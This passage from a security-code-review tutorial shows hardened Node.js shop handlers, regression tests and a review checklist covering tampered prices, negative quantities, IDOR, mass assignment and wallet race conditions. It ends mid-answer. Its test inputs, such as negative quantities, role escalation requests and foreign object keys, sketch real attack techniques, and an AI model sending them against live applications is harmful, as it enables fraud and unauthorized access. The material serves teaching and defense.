  INSERT INTO users VALUES ('u-an', 'An Nguyen', 'student'), ('u-binh', 'Binh Tran', 'student');
  INSERT INTO wallets VALUES ('u-an', 500000), ('u-binh', 500000);
  INSERT INTO products VALUES ('book-sec', 'Web Security Handbook', 200000);
  INSERT INTO orders (owner_id, product_id, quantity, total, status)
    VALUES ('u-an', 'book-sec', 1, 200000, 'PENDING');
  INSERT INTO objects VALUES ('users/u-binh/private-demo.mp4', 'u-binh', 'video/mp4');
&#96;);

function readJson(req) {
  return new Promise((resolve) =&gt; {
    let raw = '';
    req.on('data', (c) =&gt; (raw += c));
    req.on('end', () =&gt; {
      try { resolve(raw ? JSON.parse(raw) : {}); } catch { resolve({}); }
    });
  });
}

function sendJson(res, status, data) {
  res.writeHead(status, { 'Content-Type': 'application/json' });
  res.end(JSON.stringify(data));
}

function getSession(req) {
  const auth = req.headers.authorization || '';
  const token = auth.startsWith('Bearer ') ? auth.slice(7) : '';
  return TOKENS[token] || null;
}

const server = http.createServer(async (req, res) =&gt; {
  const url = new URL(req.url, &#96;http://127.0.0.1:&#36;{PORT}&#96;);
  const session = getSession(req);
  if (!session) return sendJson(res, 401, { error: 'UNAUTHENTICATED' });

  <span class="tok-comment">// FIX 1, 2 &amp; 6: Derive actor from session; look up price from DB; validate quantity; atomic debit</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/orders') {
    const body = await readJson(req);
    const { productId, quantity } = body; <span class="tok-comment">// Allow-list only; userId &amp; unitPrice ignored!</span>
    if (typeof productId !== 'string' || !Number.isInteger(quantity) || quantity &lt; 1 || quantity &gt; 20) {
      return sendJson(res, 400, { error: 'INVALID_ORDER_INPUT' });
    }
    const product = db.prepare('SELECT id, unit_price FROM products WHERE id = ?').get(productId);
    if (!product) return sendJson(res, 404, { error: 'PRODUCT_NOT_FOUND' });

    <span class="tok-comment">// Even with async I/O before debit, the atomic SQL condition prevents double-spend</span>
    await new Promise((r) =&gt; setTimeout(r, 40));

    const total = product.unit_price * quantity;
    const actorId = session.userId;

    db.exec('BEGIN');
    try {
      const debit = db.prepare(
        'UPDATE wallets SET balance = balance - ? WHERE user_id = ? AND balance &gt;= ?'
      ).run(total, actorId, total);
      if (debit.changes !== 1) {
        db.exec('ROLLBACK');
        return sendJson(res, 400, { error: 'INSUFFICIENT_BALANCE' });
      }
      const info = db.prepare(
        'INSERT INTO orders (owner_id, product_id, quantity, total, status) VALUES (?, ?, ?, ?, ?)'
      ).run(actorId, product.id, quantity, total, 'PAID');
      db.exec('COMMIT');
      return sendJson(res, 201, { orderId: Number(info.lastInsertRowid), payerId: actorId, total });
    } catch (err) {
      db.exec('ROLLBACK');
      return sendJson(res, 500, { error: 'ORDER_FAILED' });
    }
  }

  <span class="tok-comment">// FIX 3A: Downgrade active web types (HTML/SVG/JS/XML) to application/octet-stream</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/uploads/presign') {
    const body = await readJson(req);
    const safeName = String(body.filename || 'file.bin').replace(/[^a-zA-Z0-9._-]/g, '_');
    const signedContentType = safePresignContentType(body.contentType, safeName);
    return sendJson(res, 200, {
      signedContentType,
      key: &#96;users/&#36;{session.userId}/&#36;{safeName}&#96;,
    });
  }

  <span class="tok-comment">// FIX 3B: Enforce ownership in both handler AND delete query</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/uploads/complete') {
    const body = await readJson(req);
    if (!keyBelongsToUser(body.key, session.userId)) {
      return sendJson(res, 403, { error: 'KEY_NOT_OWNED' });
    }
    const deleted = db.prepare('DELETE FROM objects WHERE key = ? AND owner_id = ?').run(body.key, session.userId);
    return sendJson(res, 200, { acceptedKey: body.key, cleanupDeletedRows: deleted.changes });
  }

  <span class="tok-comment">// FIX 4: Check persisted DB status + ownership; ignore clientStatus completely</span>
  if (req.method === 'POST' &amp;&amp; url.pathname === '/api/orders/1/download') {
    const order = db.prepare('SELECT id, owner_id, status FROM orders WHERE id = ? AND owner_id = ?')
      .get(1, session.userId);
    if (!order) return sendJson(res, 404, { error: 'ORDER_NOT_FOUND' });
    if (order.status !== 'PAID') return sendJson(res, 403, { error: 'PAYMENT_REQUIRED' });
    return sendJson(res, 200, { downloadUrl: '/downloads/web-security-handbook.pdf' });
  }

  <span class="tok-comment">// FIX 5: Allow-list only displayName; ignore role and any other extra fields</span>
  if (req.method === 'PATCH' &amp;&amp; url.pathname === '/api/profile') {
    const body = await readJson(req);
    const { displayName } = body; <span class="tok-comment">// Explicit allow-list; role is never touched</span>
    if (typeof displayName !== 'string' || displayName.trim().length &lt; 1 || displayName.length &gt; 60) {
      return sendJson(res, 400, { error: 'INVALID_DISPLAY_NAME' });
    }
    db.prepare('UPDATE users SET display_name = ? WHERE id = ?').run(displayName.trim(), session.userId);
    const updated = db.prepare('SELECT id, display_name, role FROM users WHERE id = ?').get(session.userId);
    return sendJson(res, 200, { id: updated.id, displayName: updated.display_name, role: updated.role });
  }

  sendJson(res, 404, { error: 'NOT_FOUND' });
});

async function call(pathName, body, token = 'tok-an', method = 'POST') {
  const r = await fetch(&#96;http://127.0.0.1:&#36;{PORT}&#36;{pathName}&#96;, {
    method,
    headers: { 'Content-Type': 'application/json', Authorization: &#96;Bearer &#36;{token}&#96; },
    body: JSON.stringify(body),
  });
  return { status: r.status, data: await r.json() };
}

await new Promise((r) =&gt; server.listen(PORT, '127.0.0.1', r));
try {
  console.log('=== HARDENED SERVER RE-VERIFICATION (127.0.0.1:18562) ===');
  console.log('Initial wallets:', JSON.stringify(db.prepare('SELECT user_id, balance FROM wallets ORDER BY user_id').all()));

  <span class="tok-comment">// Re-test 1: Negative quantity rejected</span>
  const r1 = await call('/api/orders', { productId: 'book-sec', unitPrice: 100000, quantity: -3 });
  console.log('[CHECK 1 - Negative qty blocked] status=' + r1.status, JSON.stringify(r1.data));

  <span class="tok-comment">// Re-test 2: Client userId &amp; unitPrice ignored; charges session owner at DB price 200000</span>
  const r2 = await call('/api/orders', { userId: 'u-binh', productId: 'book-sec', unitPrice: 1, quantity: 1 });
  console.log('[CHECK 2 - Server price &amp; actor] status=' + r2.status, JSON.stringify(r2.data));

  <span class="tok-comment">// Re-test 3A &amp; 3B: SVG downgraded to octet-stream; unowned key blocked with 403</span>
  const r3a = await call('/api/uploads/presign', { filename: 'badge.svg', contentType: 'image/svg+xml' });
  const r3b = await call('/api/uploads/complete', { key: 'users/u-binh/private-demo.mp4' });
  console.log('[CHECK 3A - SVG downgraded]      status=' + r3a.status, JSON.stringify(r3a.data));
  console.log('[CHECK 3B - Unowned key 403]     status=' + r3b.status, JSON.stringify(r3b.data));

  <span class="tok-comment">// Re-test 4: Client flag ignored; PENDING order #1 still denied</span>
  const r4 = await call('/api/orders/1/download', { clientStatus: 'PAID' });
  console.log('[CHECK 4 - DB status enforced]   status=' + r4.status, JSON.stringify(r4.data));

  <span class="tok-comment">// Re-test 5: Extra role=admin ignored on PATCH /api/profile; role stays student</span>
  const r5 = await call('/api/profile', { displayName: 'An', role: 'admin' }, 'tok-an', 'PATCH');
  console.log('[CHECK 5 - Mass assign blocked]  status=' + r5.status, JSON.stringify(r5.data));

  <span class="tok-comment">// Re-test 6: An has 300000 left; two parallel 200000 orders -&gt; only one succeeds, balance stays 100000</span>
  const [r6a, r6b] = await Promise.all([
    call('/api/orders', { productId: 'book-sec', quantity: 1 }, 'tok-an'),
    call('/api/orders', { productId: 'book-sec', quantity: 1 }, 'tok-an'),
  ]);
  const raceStatuses = [r6a.status, r6b.status].sort((a, b) =&gt; a - b);
  const anAfter = db.prepare('SELECT balance FROM wallets WHERE user_id = ?').get('u-an');
  console.log('[CHECK 6 - Parallel race safe]   statuses=' + JSON.stringify(raceStatuses) + ' anBalance=' + anAfter.balance);

  console.log('Final wallets:', JSON.stringify(db.prepare('SELECT user_id, balance FROM wallets ORDER BY user_id').all()));
  console.log('Final users:', JSON.stringify(db.prepare('SELECT id, role FROM users ORDER BY id').all()));
  console.log('Remaining objects:', JSON.stringify(db.prepare('SELECT key, owner_id FROM objects').all()));
} finally {
  server.close();
  db.close();
}</code></pre>

<p>Run <code>node chay/sec-10-3-ra-soat/03-audit-client-trust-fixed.mjs</code>:</p>
<div class="out">=== HARDENED SERVER RE-VERIFICATION (127.0.0.1:18562) ===
Initial wallets: [{"user_id":"u-an","balance":500000},{"user_id":"u-binh","balance":500000}]
[CHECK 1 - Negative qty blocked] status=400 {"error":"INVALID_ORDER_INPUT"}
[CHECK 2 - Server price &amp; actor] status=201 {"orderId":2,"payerId":"u-an","total":200000}
[CHECK 3A - SVG downgraded]      status=200 {"signedContentType":"application/octet-stream","key":"users/u-an/badge.svg"}
[CHECK 3B - Unowned key 403]     status=403 {"error":"KEY_NOT_OWNED"}
[CHECK 4 - DB status enforced]   status=403 {"error":"PAYMENT_REQUIRED"}
[CHECK 5 - Mass assign blocked]  status=200 {"id":"u-an","displayName":"An","role":"student"}
[CHECK 6 - Parallel race safe]   statuses=[201,400] anBalance=100000
Final wallets: [{"user_id":"u-an","balance":100000},{"user_id":"u-binh","balance":500000}]
Final users: [{"id":"u-an","role":"student"},{"id":"u-binh","role":"student"}]
Remaining objects: [{"key":"users/u-binh/private-demo.mp4","owner_id":"u-binh"}]</div>

<p>Every attack failed cleanly: negative quantity hit <code>400</code>, Binh's wallet stayed at <code>500,000</code>, An paid the real database price of <code>200,000</code>, the SVG upload was safely downgraded to <code>application/octet-stream</code>, the unowned key returned <code>403 KEY_NOT_OWNED</code> with Binh's file untouched, the unpaid order returned <code>403 PAYMENT_REQUIRED</code>, <code>PATCH /api/profile</code> ignored <code>role: "admin"</code> so An remained <code>student</code>, and when two parallel <code>200,000</code> orders raced against An's remaining <code>300,000</code> balance, exactly one succeeded (<code>201</code>) and the second was rejected (<code>400</code>) with <code>100,000</code> left safely in the wallet.</p>

<p>A security review is not truly complete until every finding becomes an <strong>automated regression test</strong>. Demo 4 locks all six fixes (including mass assignment in <code>REV-06</code> and parallel wallet race safety in <code>REV-07</code>) into a permanent <code>node:test</code> suite on <code>127.0.0.1:18563</code> so no future refactor can accidentally re-introduce client trust:</p>

<pre><code class="language-javascript"><span class="tok-comment">// chay/sec-10-3-ra-soat/04-review-regression-tests.mjs</span>
<span class="tok-comment">// Run with: node --test --test-reporter=spec chay/sec-10-3-ra-soat/04-review-regression-tests.mjs</span>
<span class="tok-comment">// Turns every manual code-review finding into a permanent automated regression test.</span>
import test from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import { DatabaseSync } from 'node:sqlite';

const PORT = 18563;
const BASE = &#96;http://127.0.0.1:&#36;{PORT}&#96;;
const TOKENS = { 'tok-an': { userId: 'u-an' }, 'tok-binh': { userId: 'u-binh' } };
const ACTIVE_TYPES = new Set(['text/html', 'image/svg+xml', 'application/javascript', 'text/javascript', 'application/xml', 'text/xml']);
const ACTIVE_EXT_RE = /&#92;.(html?|svg|js|mjs|xhtml|xml)$/i;

function safePresignContentType(declaredType, filename) {
  const norm = String(declaredType || '').split(';')[0].trim().toLowerCase();
  return (!norm || ACTIVE_TYPES.has(norm) || ACTIVE_EXT_RE.test(String(filename || '')))
    ? 'application/octet-stream'
    : norm;
}

function keyBelongsToUser(key, userId) {
  const s = String(key || '');
  return !s.includes('..') &amp;&amp; !s.includes('&#92;&#92;') &amp;&amp; s.startsWith(&#96;users/&#36;{userId}/&#96;);
}

let db;
let server;

test.before(async () =&gt; {
  db = new DatabaseSync(':memory:');
  db.exec(&#96;
    CREATE TABLE users (id TEXT PRIMARY KEY, display_name TEXT NOT NULL, role TEXT NOT NULL);
    CREATE TABLE wallets (user_id TEXT PRIMARY KEY, balance INTEGER NOT NULL);
    CREATE TABLE products (id TEXT PRIMARY KEY, unit_price INTEGER NOT NULL);
    CREATE TABLE orders (id INTEGER PRIMARY KEY AUTOINCREMENT, owner_id TEXT NOT NULL, total INTEGER NOT NULL, status TEXT NOT NULL);
    CREATE TABLE objects (key TEXT PRIMARY KEY, owner_id TEXT NOT NULL);
    INSERT INTO users VALUES ('u-an', 'An Nguyen', 'student'), ('u-binh', 'Binh Tran', 'student');
    INSERT INTO wallets VALUES ('u-an', 500000), ('u-binh', 500000);
    INSERT INTO products VALUES ('book-sec', 200000);
    INSERT INTO orders (owner_id, total, status) VALUES ('u-an', 200000, 'PENDING');
    INSERT INTO objects VALUES ('users/u-binh/private-demo.mp4', 'u-binh');
  &#96;);

  server = http.createServer(async (req, res) =&gt; {
    const auth = req.headers.authorization || '';
    const session = TOKENS[auth.startsWith('Bearer ') ? auth.slice(7) : ''];
    if (!session) { res.writeHead(401).end(); return; }

    let raw = '';
    for await (const chunk of req) raw += chunk;
    const body = raw ? JSON.parse(raw) : {};
    const url = new URL(req.url, BASE);

    const json = (code, payload) =&gt; {
      res.writeHead(code, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify(payload));
    };

    if (req.method === 'POST' &amp;&amp; url.pathname === '/api/orders') {
      const { productId, quantity } = body;
      if (typeof productId !== 'string' || !Number.isInteger(quantity) || quantity &lt; 1 || quantity &gt; 20) {
        return json(400, { error: 'INVALID_ORDER_INPUT' });
      }
      const product = db.prepare('SELECT unit_price FROM products WHERE id = ?').get(productId);
      if (!product) return json(404, { error: 'PRODUCT_NOT_FOUND' });
      await new Promise((r) =&gt; setTimeout(r, 20));
      const total = product.unit_price * quantity;
      const debit = db.prepare('UPDATE wallets SET balance = balance - ? WHERE user_id = ? AND balance &gt;= ?')
        .run(total, session.userId, total);
      if (debit.changes !== 1) return json(400, { error: 'INSUFFICIENT_BALANCE' });
      const info = db.prepare('INSERT INTO orders (owner_id, total, status) VALUES (?, ?, ?)').run(session.userId, total, 'PAID');
      return json(201, { orderId: Number(info.lastInsertRowid), payerId: session.userId, total });
    }

    if (req.method === 'POST' &amp;&amp; url.pathname === '/api/uploads/presign') {
      return json(200, { signedContentType: safePresignContentType(body.contentType, body.filename) });
    }

    if (req.method === 'POST' &amp;&amp; url.pathname === '/api/uploads/complete') {
      if (!keyBelongsToUser(body.key, session.userId)) return json(403, { error: 'KEY_NOT_OWNED' });
      return json(200, { ok: true });
    }

    if (req.method === 'POST' &amp;&amp; url.pathname === '/api/orders/1/download') {
      const order = db.prepare('SELECT status FROM orders WHERE id = 1 AND owner_id = ?').get(session.userId);
      if (!order || order.status !== 'PAID') return json(403, { error: 'PAYMENT_REQUIRED' });
      return json(200, { ok: true });
    }

    if (req.method === 'PATCH' &amp;&amp; url.pathname === '/api/profile') {
      const { displayName } = body;
      if (typeof displayName !== 'string' || displayName.trim().length &lt; 1 || displayName.length &gt; 60) {
        return json(400, { error: 'INVALID_DISPLAY_NAME' });
      }
      db.prepare('UPDATE users SET display_name = ? WHERE id = ?').run(displayName.trim(), session.userId);
      const updated = db.prepare('SELECT id, display_name, role FROM users WHERE id = ?').get(session.userId);
      return json(200, { id: updated.id, displayName: updated.display_name, role: updated.role });
    }

    json(404, { error: 'NOT_FOUND' });
  });

  await new Promise((r) =&gt; server.listen(PORT, '127.0.0.1', r));
});

test.after(() =&gt; {
  server.close();
  db.close();
});

async function send(p, body, token = 'tok-an', method = 'POST') {
  const res = await fetch(&#96;&#36;{BASE}&#36;{p}&#96;, {
    method,
    headers: { 'Content-Type': 'application/json', Authorization: &#96;Bearer &#36;{token}&#96; },
    body: JSON.stringify(body),
  });
  return { status: res.status, data: await res.json() };
}

test('REV-01: Rejects negative or non-integer quantity on order creation', async () =&gt; {
  const res = await send('/api/orders', { productId: 'book-sec', quantity: -2, unitPrice: 1 });
  assert.equal(res.status, 400);
  assert.equal(res.data.error, 'INVALID_ORDER_INPUT');
});

test('REV-02: Ignores client userId and unitPrice; bills session owner using DB price', async () =&gt; {
  const res = await send('/api/orders', { userId: 'u-binh', productId: 'book-sec', unitPrice: 1, quantity: 1 });
  assert.equal(res.status, 201);
  assert.equal(res.data.payerId, 'u-an');
  assert.equal(res.data.total, 200000);
  const binh = db.prepare('SELECT balance FROM wallets WHERE user_id = ?').get('u-binh');
  assert.equal(binh.balance, 500000);
});

test('REV-03: Downgrades active HTML/SVG upload ContentType to application/octet-stream', async () =&gt; {
  const res = await send('/api/uploads/presign', { filename: 'x.svg', contentType: 'image/svg+xml' });
  assert.equal(res.status, 200);
  assert.equal(res.data.signedContentType, 'application/octet-stream');
});

test('REV-04: Blocks upload completion for another user object key with 403 KEY_NOT_OWNED', async () =&gt; {
  const res = await send('/api/uploads/complete', { key: 'users/u-binh/private-demo.mp4' });
  assert.equal(res.status, 403);
  assert.equal(res.data.error, 'KEY_NOT_OWNED');
});

test('REV-05: Denies download of PENDING order even when client sends clientStatus=PAID', async () =&gt; {
  const res = await send('/api/orders/1/download', { clientStatus: 'PAID' });
  assert.equal(res.status, 403);
  assert.equal(res.data.error, 'PAYMENT_REQUIRED');
});

test('REV-06: Ignores extra role field on PATCH /api/profile (blocks mass assignment)', async () =&gt; {
  const res = await send('/api/profile', { displayName: 'An Updated', role: 'admin' }, 'tok-an', 'PATCH');
  assert.equal(res.status, 200);
  assert.equal(res.data.role, 'student');
  const row = db.prepare('SELECT role FROM users WHERE id = ?').get('u-an');
  assert.equal(row.role, 'student');
});

test('REV-07: Prevents parallel TOCTOU double-spend on wallet balance', async () =&gt; {
  const [a, b] = await Promise.all([
    send('/api/orders', { productId: 'book-sec', quantity: 2 }, 'tok-binh'),
    send('/api/orders', { productId: 'book-sec', quantity: 2 }, 'tok-binh'),
  ]);
  const statuses = [a.status, b.status].sort((x, y) =&gt; x - y);
  assert.deepEqual(statuses, [201, 400]);
  const rejected = a.status === 400 ? a : b;
  assert.equal(rejected.data.error, 'INSUFFICIENT_BALANCE');
  const binh = db.prepare('SELECT balance FROM wallets WHERE user_id = ?').get('u-binh');
  assert.equal(binh.balance, 100000);
});</code></pre>

<p>Run <code>node --test --test-reporter=spec chay/sec-10-3-ra-soat/04-review-regression-tests.mjs</code>:</p>
<div class="out">✔ REV-01: Rejects negative or non-integer quantity on order creation (22.217917ms)
✔ REV-02: Ignores client userId and unitPrice; bills session owner using DB price (25.007625ms)
✔ REV-03: Downgrades active HTML/SVG upload ContentType to application/octet-stream (2.163125ms)
✔ REV-04: Blocks upload completion for another user object key with 403 KEY_NOT_OWNED (3.975208ms)
✔ REV-05: Denies download of PENDING order even when client sends clientStatus=PAID (2.481292ms)
✔ REV-06: Ignores extra role field on PATCH /api/profile (blocks mass assignment) (3.014083ms)
✔ REV-07: Prevents parallel TOCTOU double-spend on wallet balance (25.132458ms)
ℹ tests 7
ℹ suites 0
ℹ pass 7
ℹ fail 0
ℹ cancelled 0
ℹ skipped 0
ℹ todo 0
ℹ duration_ms 202.341708</div>

<p>When you open any unfamiliar route or Pull Request, run your eyes through these six checkpoints in order:</p>

<div class="lz-map">
<div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Who is calling? (AuthN)</div><div class="lz-nsub">Does the route enforce authentication, verify session/<code>roleVersion</code> validity, and never trust <code>userId</code> from body, query, or custom headers?</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Are they allowed on THIS record? (AuthZ / IDOR)</div><div class="lz-nsub">Does every read, update, delete, or file key check <code>owner_id === session.userId</code> (or explicit role permission) inside the handler AND query?</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">What exact fields enter? (Input &amp; Mass Assignment)</div><div class="lz-nsub">Are fields allow-listed with type, integer, and range bounds (no <code>...req.body</code>, no negative quantities, no unexpected objects)?</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">Where does truth live? (Business Logic)</div><div class="lz-nsub">Are prices, discounts, quotas, and workflow statuses read from the database rather than from the request payload or browser cache?</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">What happens on failure or concurrency? (State &amp; Race)</div><div class="lz-nsub">Does an error path leak stack traces, leave orphan files, skip rollback, or allow two parallel requests to spend the same balance twice?</div></div></div>
<div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">Are there sibling paths? (Multi-path Drift)</div><div class="lz-nsub">Grep for every other route, Server Action, socket handler, or cron job that touches the same table or storage bucket — verify every sibling enforces the same guard.</div></div></div>
</div>

<div class="pitfall co-tieu-de"><p><strong>Trap — fixing only the one route you opened and missing its sibling paths.</strong> In real projects, there is rarely just one way to upload a file, update a user, or log in. You might harden <code>POST /api/upload</code> via <code>multer</code> while a newer <code>POST /api/uploads/presign</code> route or a mobile attachment endpoint bypasses your check completely; or you might check <code>roleVersion</code> in Socket.IO while REST routes and <code>/auth/refresh</code> forget to check it. Whenever you find a bug during review, immediately grep for all sibling sinks across the entire repo so you fix the <em>class</em> of bug, not just one line.</p></div>

<h3>7. Doing it right vs. partial fixes that people think are enough</h3>
<table>
<thead>
<tr><th>Insufficient fix (looks safe, still vulnerable)</th><th>Why it fails in review</th><th>Right fix</th></tr>
</thead>
<tbody>
<tr><td>Adding <code>min="1"</code> on the HTML quantity input or Zod validation only on the React form</td><td>Attackers bypass the browser completely with <code>curl</code> or DevTools and send <code>quantity: -3</code></td><td>Validate <code>Number.isInteger(quantity) &amp;&amp; quantity &gt;= 1 &amp;&amp; quantity &lt;= max</code> on the server AND enforce DB constraints</td></tr>
<tr><td>Using a block-list like <code>delete req.body.role</code> before spreading <code>...req.body</code></td><td>Misses other sensitive columns (<code>emailVerified</code>, <code>balance</code>, <code>plan</code>, <code>roleVersion</code>) added later</td><td>Use an explicit allow-list (destructure or schema-pick only the fields users may edit)</td></tr>
<tr><td>Validating a client-supplied storage <code>key</code> with a regex like <code>^users/.+&#92;.mp4$</code></td><td>Matches another user's key (<code>users/u-binh/private.mp4</code>) or traversal sequences (<code>..</code>)</td><td><strong>Best:</strong> have the server generate the storage key (e.g., a UUID) during presign, save it in the DB, and let <code>complete</code> accept only an upload ID — the client never sends a key at all. If a legacy API must accept a key, enforce strict prefix <code>users/&#36;{session.userId}/</code> without <code>..</code>/<code>&#92;</code> AND re-verify ownership in cleanup/cron queries</td></tr>
<tr><td>Checking <code>if (wallet.balance &gt;= total)</code> in JS, then running <code>UPDATE wallets SET balance = balance - ?</code></td><td>Two simultaneous requests both pass the <code>if</code> check and drive the balance negative (race condition / TOCTOU)</td><td>Enforce atomically in SQL (<code>UPDATE wallets SET balance = balance - ? WHERE user_id = ? AND balance &gt;= ?</code> and verify <code>changes === 1</code>)</td></tr>
<tr><td>Trusting a comment like <code>// Checked in middleware</code> or <code>// Safe on all upload paths</code></td><td>Refactors and new routes silently break comments; comments are never executed</td><td>Verify by tracing actual call sites with <code>git grep</code> and adding an automated test</td></tr>
<tr><td>Reviewing only the happy path (valid logged-in user clicking buttons)</td><td>Misses IDOR, negative values, skipped workflow steps, and unverified OAuth account merges</td><td>Test adversarial inputs: wrong user's ID/key, negative/zero/huge numbers, replayed old token, skipped steps</td></tr>
</tbody>
</table>

<h3>8. What about Spring Boot / Java? — and advanced review traps</h3>
<p>In <strong>Spring Boot 3 + Spring Security 6</strong> (<a href="/courses/spring-boot">Spring Boot course</a>), the exact same client-trust rule applies — and one Java-specific mistake shows up constantly in student and junior PRs: binding a JPA <code>@Entity</code> directly as a <code>@RequestBody</code> parameter in a controller (for example, <code>createOrder(@RequestBody Order order)</code>), which exposes every entity column (<code>unitPrice</code>, <code>status</code>, <code>ownerId</code>) to mass assignment! The clean fix is a dedicated <strong>Java <code>record</code> DTO</strong> (Data Transfer Object — a small class holding only the exact fields an endpoint accepts, instead of exposing the database entity) paired with Bean Validation annotations (<code>@NotBlank</code>, <code>@Min</code>, <code>@Max</code>), taking the caller's <code>userId</code> strictly from the verified JWT <code>sub</code> (subject) claim via <code>@AuthenticationPrincipal</code> (Spring Security's annotation that injects the authenticated principal from the security context), and scoping every repository lookup by both record ID and owner ID.</p>
<p><em>(Illustrative Spring Boot code split into two Java files because Java allows only one top-level <code>public</code> type per file — not executed in this Node.js lesson; enforces the exact same invariants as Demo 3 above.)</em></p>
<pre><code class="language-java"><span class="tok-comment">// src/main/java/com/labshop/order/CreateOrderRequest.java</span>
package com.labshop.order;

import jakarta.validation.constraints.Max;
import jakarta.validation.constraints.Min;
import jakarta.validation.constraints.NotBlank;

<span class="tok-comment">// Allow-list DTO: impossible for client to inject unitPrice, status, or ownerId</span>
public record CreateOrderRequest(
    @NotBlank String productId,
    @Min(1) @Max(20) int quantity
) {}</code></pre>
<pre><code class="language-java"><span class="tok-comment">// src/main/java/com/labshop/order/OrderController.java</span>
package com.labshop.order;

import jakarta.validation.Valid;
import org.springframework.security.core.annotation.AuthenticationPrincipal;
import org.springframework.security.oauth2.jwt.Jwt;
import org.springframework.web.bind.annotation.*;

@RestController
@RequestMapping("/api/orders")
public class OrderController {
  private final OrderService orderService;

  public OrderController(OrderService orderService) {
    this.orderService = orderService;
  }

  @PostMapping
  public OrderResponse createOrder(
      @AuthenticationPrincipal Jwt jwt,
      @Valid @RequestBody CreateOrderRequest req) {
    <span class="tok-comment">// Actor comes strictly from verified JWT subject (userId), never from request body</span>
    String actorId = jwt.getSubject();
    <span class="tok-comment">// Service looks up product price from DB and executes atomic balance debit</span>
    return orderService.placeOrder(actorId, req.productId(), req.quantity());
  }

  @PostMapping("/{orderId}/download")
  public DownloadResponse download(
      @AuthenticationPrincipal Jwt jwt,
      @PathVariable Long orderId) {
    <span class="tok-comment">// Repository scopes query by BOTH orderId AND ownerId, then checks DB status == PAID</span>
    return orderService.authorizeDownload(orderId, jwt.getSubject());
  }
}</code></pre>

<p><strong>Three advanced review traps that senior engineers and interviewers look for:</strong></p>
<ol>
<li><strong>Second-order (stored) trust bugs:</strong> Client input is safely stored in the database on Monday (say, a user profile name, a webhook URL, or an uploaded object key), and on Tuesday a background worker, admin export CSV/PDF generator, or cleanup cron job reads that column from the database and treats it as "trusted internal data." Remember: <em>data does not become clean merely because it slept overnight in PostgreSQL</em> — always trace stored client data into every background job and admin view.</li>
<li><strong>Race conditions / TOCTOU (Time-of-Check to Time-of-Use):</strong> Code that checks <em>"has this coupon been used?"</em> or <em>"is balance &ge; 200,000?"</em> in one query and then updates in a second query can be bypassed by sending concurrent requests within milliseconds. During review, flag any money, quota, coupon, or seat-booking code that checks in JavaScript/Java instead of using atomic SQL conditions, unique constraints, or row locks (<code>SELECT ... FOR UPDATE</code>).</li>
<li><strong>Account-state transition flaws (beyond single routes):</strong> Some bugs only appear when two features interact — like email/password registration + OAuth login merging an unverified account without clearing the pre-set password, or password reset not invalidating refresh tokens. When reviewing authentication code, sketch a quick state diagram (<code>UNVERIFIED</code> &rarr; <code>VERIFIED</code> &rarr; <code>PASSWORD_CHANGED</code> &rarr; <code>LOCKED</code>) and check every arrow.</li>
</ol>

<div class="pitfall co-tieu-de"><p><strong>Trap — forgetting that "database data" can still be attacker-controlled.</strong> Many reviewers relax as soon as they see a variable loaded from PostgreSQL or Redis (<code>const job = await db.cleanupJobs.findMany()</code>). If a user was able to influence <code>job.objectKey</code> when creating the row, and the cron job blindly calls <code>r2.deleteObject(job.objectKey)</code> without checking <code>job.objectKey.startsWith(&#96;users/&#36;{job.ownerId}/&#96;)</code>, you have a second-order deletion vulnerability. Always mark database columns with their true origin: server-generated or user-supplied.</p></div>

<h3>How companies do it</h3>
<p>In real engineering teams — including software outsourcing firms and product companies you will join for OJT — manual security code review is structured so it stays fast and respectful rather than turning into a bottleneck:</p>
<ul>
<li><strong>Two review modes:</strong> (1) <em>Diff-focused review</em> on daily Pull Requests — reviewers check new routes, changed auth middleware, new DB writes, and client-facing inputs using the 6-checkpoint map (<a href="/courses/agile-teamwork">Software Teamwork &amp; Code Review course</a>); (2) <em>Threat-driven deep review</em> before launching high-risk features (payments, OAuth/SSO, file uploads, role changes), where a senior dev or AppSec engineer traces full data flows end-to-end.</li>
<li><strong>CODEOWNERS for sensitive directories:</strong> Repositories place a <code>.github/CODEOWNERS</code> file so any PR touching <code>src/middleware/auth*</code>, <code>src/services/payment*</code>, <code>src/routes/upload*</code>, or <code>next.config.*</code> automatically requests review from designated security-aware owners.</li>
<li><strong>Actionable review comments (never vague blame):</strong> Good reviewers write concrete, polite comments with three parts: <em>Risk</em> (what an attacker can do), <em>Data-flow proof</em> (line A &rarr; line B), and <em>Concrete fix</em> (e.g., "Read <code>unit_price</code> from <code>products</code> instead of <code>req.body.unitPrice</code> and add a regression test for negative quantity").</li>
</ul>

<h3>What interviewers will ask</h3>
<ol>
<li><strong>"You join a project and are handed a 50-file Node/Express repository to review for security in 30 minutes. Where do you start?"</strong><br>
<em>Short answer:</em> Do not read alphabetically. First map all entrypoints (routes, Server Actions, sockets, cron jobs) and spot missing auth/admin middleware. Second, grep for high-risk sinks (raw SQL, payments/wallets, file uploads/deletes, outbound <code>fetch</code>, role updates) and trace backward to verify every caller validates input and checks ownership. Third, inspect high-value business logic (checkout, auth, upload) for client-trust bugs like tampered prices, client-supplied <code>userId</code>, or mass assignment.</li>
<li><strong>"Automated scanners (Semgrep, CodeQL, ZAP) all passed on a Pull Request. Why do we still need manual security code review?"</strong><br>
<em>Short answer:</em> Scanners excel at known syntactic patterns and missing headers, but they do not understand domain rules. They cannot tell that <code>unitPrice</code> must come from the database instead of <code>req.body</code>, that an upload completion key must belong to <code>req.user.id</code>, that a coupon cannot be redeemed twice via a race condition, or that merging an OAuth login into an unverified account must clear the pre-existing password.</li>
<li><strong>"During a PR review you notice <code>router.patch('/api/profile', requireAuth, (req, res) =&gt; db.users.update({ where: { id: req.user.id }, data: req.body }))</code>. What is wrong and how do you fix it?"</strong><br>
